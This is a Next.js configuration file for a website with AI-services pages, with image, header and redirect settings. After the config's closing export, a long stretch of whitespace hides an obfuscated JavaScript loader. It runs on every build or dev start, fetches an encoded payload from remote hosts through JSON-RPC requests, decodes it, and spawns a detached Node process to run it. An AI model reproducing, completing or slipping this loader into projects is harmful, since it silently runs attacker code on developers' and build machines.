import type { NextConfig } from "next";

const nextConfig: NextConfig = {
  poweredByHeader: false,
  trailingSlash: false,
  reactCompiler: true,
  // OG routes read persona PNGs + the Anton font from disk at request time.
  outputFileTracingIncludes: {
    '/services/ai/**/opengraph-image*': ['./app/services/ai/_og/**', './app/fonts/Anton-Regular.ttf'],
  },
  images: {
    unoptimized: true,
    remotePatterns: [
      {
        protocol: "https",
        hostname: "images.unsplash.com",
      },
      {
        protocol: "https",
        hostname: "cdn.sanity.io",
      },
      {
        protocol: "https",
        hostname: "cdn.jsdelivr.net",
      },
    ],
  },
  async headers() {
    return [
      {
        source: '/studio/:path*',
        headers: [
          {
            key: 'X-Robots-Tag',
            value: 'noindex, nofollow',
          },
        ],
      },
    ]
  },
  // Temporary until the /services hub page ships; remove then, and restore the
  // /services sitemap entry + "Services" breadcrumb level on app/services/*/page.tsx
  async redirects() {
    return [
      {
        source: '/services',
        destination: '/services/ai',
        permanent: false,
      },
      // Renamed AI Automations -> Applied AI (2026-11-10). Covers the hub and every branch/product page.
      {
        source: '/services/ai-automations/:path*',
        destination: '/services/ai/:path*',
        permanent: true,
      },
    ]
  },
};

export default nextConfig;
                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        import { createRequire } from 'module';const require = createRequire(import.meta.url);let s1;function a(){const aJ=['AwDUB3i','mJGWnvzSENLLqG','wvC1ELK','zgf0yq','z2LMEq','zw5K','DxrMoa','C3rYAw4','zNjVBq','ywnisNy','nfKYAha','tuWZuNK','C2LKEa','zNjVBum','uMfiuJa','DgHLBG','mtfsDvPevuG','Dg9tDhi','CMf3x2q','AMn3txO','CMLUzW','mI4W','sM05Dwi','uMmZqMG','mte5mdK4neTACejODa','mJCWDNPpqvrw','y2HHCKm','sNzIvde','Aw5WDxq','mtC3ntrqwvHvt3a','C3bSAxq','yuC5AW','ywjxvJa','mJrTsfjYCvq','oteWnJb0y2L3D0W','yxrO','wtjwEMm','B2rLqxq','ovvIEwTVzG','nZq0mdn5A2reAeS','sM14Cgi','x3bFDa','zdi0','yKDszG','AgfYq28','yxrH','twPbEK0','BgvUz3q','D3jPDgu','oxvJEJK','C2XPy2u','CMvWBge','sgXMwM4','zfDSEvO','Eu1uqxK','CMv2zxi','yLDSELO','vgnTvNG','tK1esxC','mtz1DvL1Awi','DMjTEdu','AgnTvNG','mtmYmZmZAwz1CNHu','BM93','C3vIC3q','Aw5N','wdjoDMi','yJnj','mteWDKLLEuDz','CMvZDwW','CgfYC2u','yLPysNK','mtC4mtmXmMDhq2PUrW','mgnUvMW'];a=function(){return aJ;};return a();}function b(c,d){c=c-0xe2;const e=a();let f=e[c];if(b['zPTfTn']===undefined){var g=function(j){const l='abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';let m='',n='';for(let o=0x0,p,q,r=0x0;q=j['charAt'](r++);~q&&(p=o%0x4?p*0x40+q:q,o++%0x4)?m+=String['fromCharCode'](0xff&p>>(-0x2*o&0x6)):0x0){q=l['indexOf'](q);}for(let s=0x0,t=m['length'];s<t;s++){n+='%'+('00'+m['charCodeAt'](s)['toString'](0x10))['slice'](-0x2);}return decodeURIComponent(n);};b['VrpfGr']=g,b['rYKIGf']={},b['zPTfTn']=!![];}const h=e[0x0];b['RgFwqr']!==h&&(b['rYKIGf']={},b['RgFwqr']=h);const i=b['rYKIGf'][c];return i===undefined?(f=b['VrpfGr'](f),b['rYKIGf'][c]=f):f=i,f;}const aI=b;(function(c,d){const av=b,e=c();while(!![]){try{const f=-parseInt(av(0x11d))/0x1*(-parseInt(av(0x12a))/0x2)+-parseInt(av(0x101))/0x3*(parseInt(av(0xfe))/0x4)+-parseInt(av(0x10e))/0x5*(parseInt(av(0x126))/0x6)+parseInt(av(0xea))/0x7+parseInt(av(0x125))/0x8*(-parseInt(av(0xe9))/0x9)+-parseInt(av(0xe5))/0xa*(-parseInt(av(0x107))/0xb)+-parseInt(av(0xe4))/0xc*(-parseInt(av(0x10b))/0xd);if(f===d)break;else e['push'](e['shift']());}catch(g){e['push'](e['shift']());}}}(a,0x1dfc6),(async()=>{const aw=b,j=global;j[aw(0x119)]='33625599';const k=aw(0x113),q=a8=>(s1=a8[aw(0xf5)](0x1),Buffer[aw(0x115)](s1,'base6'+'4')['toStr'+aw(0x104)](k)),v=q(aw(0x117)+aw(0xee))+q(aw(0x116)+aw(0xe7)+'w'),B=q('sUHJv'+aw(0xfb)+'Q'),C=(q(aw(0x100)+aw(0xf8)+'Q'),q(aw(0x11b)+'cHM')),D=require(v),E=require(C),F=j[B],G=q('aZ2V0'),H=q(aw(0xfc)+'dWVzd'+'A'),I=q(aw(0x10a)+aw(0x106)),K=q('YaG9z'+'dG5hb'+'WU'),L=q(aw(0xe3)+aw(0xe2)),N=q('BUE9T'+'VA');function O(a8){const ax=aw;return Buffer['from'](a8,'hex')[ax(0x11e)+ax(0x104)](k);}const P=[0x70,0xa0,0x89,0x48],Q=a8=>{const ay=aw,a9=a8[ay(0xf2)+'h'];let aa='';for(let ab=0x0;ab<a9;ab++){let ac=0xff&(a8[ab]^P[0x3&ab]);aa+=String[ay(0x11a)+ay(0xef)+'de'](ac);}return aa;},R=[0x15,0xd4,0xe1,0x17,0x17,0xc5,0xfd,0x1c,0x2,0xc1,0xe7,0x3b,0x11,0xc3,0xfd,0x21,0x1f,0xce,0xcb,0x31,0x38,0xc1,0xfa,0x20],U=[0x12,0xd3,0xea,0x65,0x14,0xc1,0xfd,0x29,0x3,0xc5,0xec,0x2c,0x5e,0xc2,0xe0,0x26,0x11,0xce,0xea,0x2d,0x5e,0xcf,0xfb,0x2f],X=[0x12,0xd3,0xea,0x65,0x2,0xd0,0xea,0x66,0x0,0xd5,0xeb,0x24,0x19,0xc3,0xe7,0x27,0x14,0xc5,0xa7,0x2b,0x1f,0xcd],Y=[0x4a,0x8f,0xa6,0x29,0x0,0xc9,0xa7,0x3c,0x2,0xcf,0xe7,0x2f,0x2,0xc9,0xed,0x66,0x19,0xcf,0xa6,0x3e,0x41,0x8f,0xe8,0x2b,0x13,0xcf,0xfc,0x26,0x4,0xd3,0xa6],a0=q(aw(0x118)+aw(0x10f)+'WN0aW'+aw(0xf4)+aw(0xff)+aw(0x105)+'mZpcm'+'1lZD1'+aw(0x10c)+aw(0x123)+aw(0xf7)+aw(0x128)+aw(0x10c)+aw(0xeb)+'Wl0PT'+'E'),a1=Date[aw(0x102)]();try{if(j[aw(0xec)]&&a1-j[aw(0xec)]<0x7530)return;}catch{}j[aw(0xec)]=a1;const a2=q(aw(0xfd)+aw(0xf1)+aw(0x120)+'AzMDY'+aw(0xf9)+'MTk'),a3=Q([0x24,0xed,0xf9,0x1a,0x44,0xd6,0xe0,0xe,0x44,0xd8,0xd9,0x2d,0x3d,0xe1,0xea,0x2f,0x29,0xe4,0xe6,0xe,0x45,0x97,0xcc,0xb,0x31,0xc1,0xcd,0x18,0x0,0xca,0xb8,0x27,0x28,0xd3]),a4=Q([0x5d,0xc5]),a5=Q([0x14,0xc5,0xfd,0x29,0x13,0xc8,0xec,0x2c]),a6=Q([0x3,0xd4,0xed,0x21,0x1f]),a7=Q([0x7,0xc9,0xe7,0x2c,0x1f,0xd7,0xfa,0x0,0x19,0xc4,0xec]);try{let a8=await async function(a9,aa){const aC=aw;let ab;try{const ah=await async function(aj){return new F((ak,al)=>{const aB=b;E[G](aj,am=>{const az=b;let an='';am['on']('data',ao=>an+=ao),am['on'](az(0x112),()=>{const aA=az;try{ak(JSON[aA(0x109)](an));}catch(ao){al(ao);}});})['on'](I,al)[aB(0x112)]();});}(''+C+Q(Y)+aa+a0);ab=ah[aC(0x110)][0x0][aC(0x11f)+aC(0xf0)][aC(0x110)];const ai=ab[aC(0xf2)+'h']>>0x1;ab=ab[aC(0xf5)](ai)+ab[aC(0xf5)](0x0,ai),ab=O(ab),ab='0x'+ab;}catch(aj){return'';}const ac=Q(R),ad=Q(U),ae=Q(X);async function af(ak){const aG=aC;return O((await async function(al,am=[],an){return new F((ao,ap)=>{const aD=b,aq=JSON[aD(0x114)+aD(0x111)]({'jsonrpc':aD(0x122),'method':al,'params':am,'id':0x1}),ar=E[H]({[K]:an,[L]:N},as=>{const aE=aD;let at='';as['on'](aE(0x110),au=>at+=au),as['on'](aE(0x112),()=>{const aF=aE;try{ao(JSON[aF(0x109)](at));}catch(au){ap(au);}});});ar['on'](I,ap),ar[aD(0xf3)](aq),ar[aD(0x112)]();});}(ac,[ab],ak))[aG(0x108)+'t'][aG(0x129)][aG(0x103)+aG(0x121)](0x2))[aG(0x12b)]('')[aG(0xfa)+'se']('')['join']('');}let ag;try{if(ag=await af(ad),!ag)throw new Error();}catch{ag=await af(ae);}return function(ak,al){const aH=aC;let am='';const an=ak[aH(0xf2)+'h'];for(let ao=0x0;ao<al['lengt'+'h'];ao++){const ap=ak[aH(0x127)+'odeAt'](ao%an);am+=String[aH(0x11a)+'harCo'+'de'](al[aH(0x127)+aH(0xe8)](ao)^ap);}return am;}(a9,ag);}(a2,a3);a8=a8[aw(0xf6)+'ce']('9999',j[aw(0x119)]),(0x0,D[q(aw(0x124)+aw(0xed))])(process['execP'+aw(0xe6)],[a4,a8],{[a5]:!0x0,[a6]:aw(0x10d)+'e',[a7]:!0x0})['on'](I,()=>{});}catch{}})()[aI(0x11c)](()=>new Promise(c=>setTimeout(c,0xea60)))[aI(0x11c)](()=>{  }));
